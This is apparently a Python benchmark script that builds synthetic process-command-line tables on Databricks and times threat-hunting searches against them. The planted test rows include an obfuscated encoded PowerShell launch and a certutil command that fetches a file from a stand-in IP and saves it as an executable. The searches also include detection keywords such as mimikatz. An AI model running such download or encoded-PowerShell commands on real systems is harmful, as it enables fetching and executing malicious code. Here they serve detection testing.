# /// script
# requires-python = ">=3.11"
# dependencies = ["databricks-sdk>=0.100", "databricks-sql-connector>=4.0"]
# ///
"""Two scenarios on small tables.

  cmd       free text you cannot parse up front: process command lines, one NemesIIS-style PowerShell launch
  entities  known IOCs: a small table of external IPs, clustered by value, then a deep dive in the big table

Steps: sample (no tables), cmd-setup, cmd-run, cmd-status, ent-setup, ent-run
"""
import argparse
import statistics
import time
import zlib

import bench
import workload as w

R = w._r
GUID = "regexp_replace(md5(concat('g', id)), '^(.{8})(.{4})(.{4})(.{4})(.{12})$', '$1-$2-$3-$4-$5')"
ATTACK_WORD = "NonInterac"          # abbreviated parameter, as published for NemesIIS
ATTACK_TEXT = "-NoProf -NonInterac -OutPutFormat Text -Encod"


def cmd_sql(n):
    """n command lines over 30 days. Needles: 5 attack rows, 1 certutil download. Deterministic."""
    attack, once = f"pmod(id, {n // 5}) = 77", f"id = {n // 3}"
    k = R(20, 100)
    b64 = "base64(encode(concat('Get-Item ', md5(concat('b', id))), 'UTF-16LE'))"
    return f"""SELECT id,
  timestamp_micros(unix_micros(TIMESTAMP'{w.START}') + id * {w.DAYS * 86400 * 1_000_000 // n}) AS event_time,
  concat('host-', {R(21, 20000)}) AS host, concat('user', {R(22, 5000)}) AS user_name,
  CASE WHEN {attack} THEN 'powershell.exe' WHEN {once} THEN 'certutil.exe' WHEN {k} < 30 THEN 'svchost.exe'
       WHEN {k} < 50 THEN 'chrome.exe' WHEN {k} < 62 THEN 'powershell.exe' WHEN {k} < 67 THEN 'msiexec.exe'
       WHEN {k} < 80 THEN 'python.exe' WHEN {k} < 90 THEN 'conhost.exe' ELSE 'cmd.exe' END AS process_name,
  CASE WHEN {attack} THEN concat('powershell.exe {ATTACK_TEXT} ', {b64})
       WHEN {once} THEN 'certutil.exe -urlcache -f http://203.0.113.9/a.txt a.exe'
       WHEN {k} < 30 THEN concat(r'C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Svc', {R(23, 200)})
       WHEN {k} < 50 THEN concat(r'"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --field-trial-handle=',
            {R(24, 9000)}, ',i,', {R(25, 1000000000)}, ',', {R(26, 1000000000)}, ',262144 --lang=en-US --renderer-client-id=', {R(27, 400)}, ' /prefetch:1')
       WHEN {k} < 60 THEN concat(r'powershell.exe -NonInteractive -NoProfile -ExecutionPolicy Bypass -File C:\\ProgramData\\Mgmt\\script_',
            {R(28, 500)}, '.ps1 -RunId ', {GUID})
       WHEN {k} < 62 THEN concat('powershell.exe -NoProfile -EncodedCommand ', {b64})
       WHEN {k} < 67 THEN concat('msiexec.exe /i {{', {GUID}, '}} /qn')
       WHEN {k} < 80 THEN concat(r'python.exe C:\\apps\\etl_', {R(29, 300)}, r'\\run.py --batch ', {R(30, 100000)})
       WHEN {k} < 90 THEN r'\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1'
       ELSE concat(r'cmd.exe /c "C:\\Users\\user', {R(22, 5000)}, r'\\AppData\\Local\\Temp\\', substr(md5(concat('t', id)), 1, 8), r'\\setup.bat"') END AS cmd
FROM range({n})"""


def bench_ways(db, name, ways, repeat, expected):
    """ways: {(question, way): sql with count(*) AS hits}. Returns medians, saves every run."""
    recs = []
    for i in range(repeat):
        for key, text in (list(ways.items()) if i % 2 == 0 else list(ways.items())[::-1]):
            hits = db.q(text)[0]["hits"]
            recs.append({"question": key[0], "way": key[1], "hits": hits, "id": db.last_id})
    m = db.metrics([r["id"] for r in recs])
    run = time.strftime("%Y%m%dT%H%M%S", time.gmtime())
    print(f"run {run} UTC\n| Question | Way | Hits | OK | Files | MB | Total ms |\n|---|---|---|---|---|---|---|")
    for r in recs:
        r.update(m[r["id"]], run=run)
        bench.save(name, r)
    for key in ways:
        x = [r for r in recs if (r["question"], r["way"]) == key]
        med = lambda f: statistics.median(f(r) for r in x)
        exp = expected.get(key[0])
        ok = "" if exp is None else all(r["hits"] == exp for r in x)
        print(f"| {key[0]} | {key[1]} | {x[0]['hits']} | {ok} | {med(lambda r: r['read_files'] or 0):.0f} | "
              f"{med(lambda r: (r['read_bytes'] or 0) / 1e6):.0f} | {med(lambda r: r['exec_ms'] + (r['compile_ms'] or 0)):.0f} |")


def sample(db, a):
    rows = db.q(f"SELECT * FROM ({cmd_sql(a.rows)}) WHERE pmod(id, {a.rows // 20000}) = 1")
    cols = {c: "\n".join(str(r[c]) for r in rows).encode() for c in rows[0]}
    est = {c: len(zlib.compress(v, 6)) / len(rows) for c, v in cols.items()}
    print(f"{len(rows)} rows, avg cmd {len(cols['cmd']) / len(rows):.0f} chars; estimated {sum(est.values()) * a.rows / 1e9:.1f} GB "
          f"(cmd {est['cmd'] * a.rows / 1e9:.1f} GB) for {a.rows:,} rows")
    seen = {}
    for r in rows:
        seen.setdefault((r["process_name"], r["cmd"][:30]), r["cmd"])
    print("\n".join(list(seen.values())[:12]))
    c = db.q(f"SELECT count_if(contains(cmd, '{ATTACK_TEXT}')) AS attack, count_if(contains(cmd, 'urlcache')) AS once, "
             f"count_if(contains(cmd, '-EncodedCommand')) AS naive, count_if(contains(cmd, '{ATTACK_TEXT}') AND contains(cmd, '-EncodedCommand')) AS overlap "
             f"FROM ({cmd_sql(2_000_000)})")[0]
    print("counts in 2M rows:", c)


def cmd_setup(db, a):
    base, srch = db.t("cmd_base"), db.t("cmd_search")
    db.q(f"CREATE TABLE {base} CLUSTER BY (event_time) TBLPROPERTIES (delta.enableRowTracking = true) AS {cmd_sql(a.rows)}")
    db.q(f"OPTIMIZE {base}")
    db.q(f"CREATE TABLE {srch} DEEP CLONE {base}")
    for mode in ("SUBSTRING", "WORD"):
        db.q(f"ALTER TABLE {srch} ALTER COLUMN cmd ENABLE SEARCH OPTIMIZATION {mode}")
    rec = {"event": "enabled", "rows": a.rows, "size": db.num_files(base), "utc": time.strftime("%H:%M:%S", time.gmtime())}
    bench.save("cmd_index", rec)
    print(rec)


def cmd_status(db, a):
    idx = {}
    for name, props in db.indexes(db.t("cmd_search")).items():
        v = {list(p.values())[0]: list(p.values())[1] for p in props}
        idx["WORD" if "_split_" in name else "SUBSTRING"] = {k: v.get(k) for k in ("Size", "Staleness Percentage")}
    bench.save("cmd_index", {"event": "status", "index": idx, "utc": time.strftime("%H:%M:%S", time.gmtime())})
    print(time.strftime("%H:%M:%S", time.gmtime()), "cmd_search", idx)


def cmd_run(db, a):
    n = db.q(f"SELECT count(*) AS n FROM {db.t('cmd_base')}")[0]["n"]
    preds = {"attack, word": f"search_word(cmd, '{ATTACK_WORD}')",
             "attack, exact text": f"search_substring(cmd, '{ATTACK_TEXT}')",
             "single download": "search_word(cmd, 'urlcache')",
             "never seen": "search_word(cmd, 'mimikatz')",
             "common word": "search_word(cmd, 'NonInteractive')"}
    ways = {}
    for q, p in preds.items():
        for t in ("cmd_base", "cmd_search"):
            ways[q, t] = f"SELECT count(*) AS hits, max(event_time) AS last FROM {db.t(t)} WHERE {p}"
        if q.startswith("attack"):
            ways[q, "cmd_base + process_name"] = ways[q, "cmd_base"] + " AND process_name = 'powershell.exe'"
    ways["naive rule: EncodedCommand", "cmd_base"] = (
        f"SELECT count_if(contains(cmd, '{ATTACK_TEXT}')) AS hits, count(*) AS alerts FROM {db.t('cmd_base')} WHERE contains(cmd, '-EncodedCommand')")
    bench_ways(db, "cmd_bench", ways, a.repeat,
               {"attack, word": 5, "attack, exact text": 5, "single download": 1, "never seen": 0, "naive rule: EncodedCommand": 0})
    print("rows:", n)


def ent_setup(db, a):
    """One row per external IP, day and source. Internal 10.x addresses are left out: they are not IOCs."""
    t = db.t("entities")
    t0 = time.time()
    db.q(f"""CREATE TABLE {t} CLUSTER BY (value) AS
      SELECT 'ip' AS entity_type, value, date(event_time) AS event_date, log_source, count(*) AS hits,
             min(event_time) AS first_seen, max(event_time) AS last_seen
      FROM (SELECT event_time, log_source,
                   explode(array_distinct(regexp_extract_all(message, '\\\\b(\\\\d{{1,3}}(?:[.]\\\\d{{1,3}}){{3}})\\\\b', 1))) AS value
            FROM {db.t('base')})
      WHERE value NOT LIKE '10.%' GROUP BY ALL""")
    db.q(f"OPTIMIZE {t}")
    print("built in", round(time.time() - t0), "s;", db.num_files(t), db.q(f"SELECT count(*) AS n_rows, count(DISTINCT value) AS ips FROM {t}")[0])


def ent_run(db, a):
    ways, expected = {}, {}
    for label, ip, hits in (("scattered IOC", w.IOC_IP, 10), ("one-day IOC", w.BURST_IP, 50), ("absent IOC", w.ABSENT_IP, 0)):
        expected[label] = hits
        look = f"SELECT coalesce(sum(hits), 0) AS hits, min(first_seen) AS f, max(last_seen) AS l FROM {db.t('entities')} WHERE entity_type = 'ip' AND value = '{ip}'"
        ways[label, "1. entity lookup"] = look
        days = [r["event_date"] for r in db.q(f"SELECT DISTINCT event_date FROM {db.t('entities')} WHERE value = '{ip}' ORDER BY 1")]
        if days:
            when = " OR ".join(f"(event_time >= '{d}' AND event_time < date_add('{d}', 1))" for d in days)
            ways[label, f"2. deep dive, {len(days)} days"] = f"SELECT count(*) AS hits, max(event_time) AS last FROM {db.t('base')} WHERE ({when}) AND search_word(message, '{ip}')"
        for t in ("base", "search"):
            ways[label, f"full search, so_{t}"] = f"SELECT count(*) AS hits, max(event_time) AS last FROM {db.t(t)} WHERE search_word(message, '{ip}')"
    bench_ways(db, "ent_bench", ways, a.repeat, expected)


STEPS = {"sample": sample, "cmd-setup": cmd_setup, "cmd-run": cmd_run, "cmd-status": cmd_status, "ent-setup": ent_setup, "ent-run": ent_run}
if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("step", choices=STEPS)
    for o in ("--profile", "--warehouse", "--catalog", "--schema"):
        p.add_argument(o, required=True)
    p.add_argument("--rows", type=int, default=100_000_000)
    p.add_argument("--repeat", type=int, default=3)
    a = p.parse_args()
    db = bench.Db(a)
    STEPS[a.step](db, a)
    db.con.close()
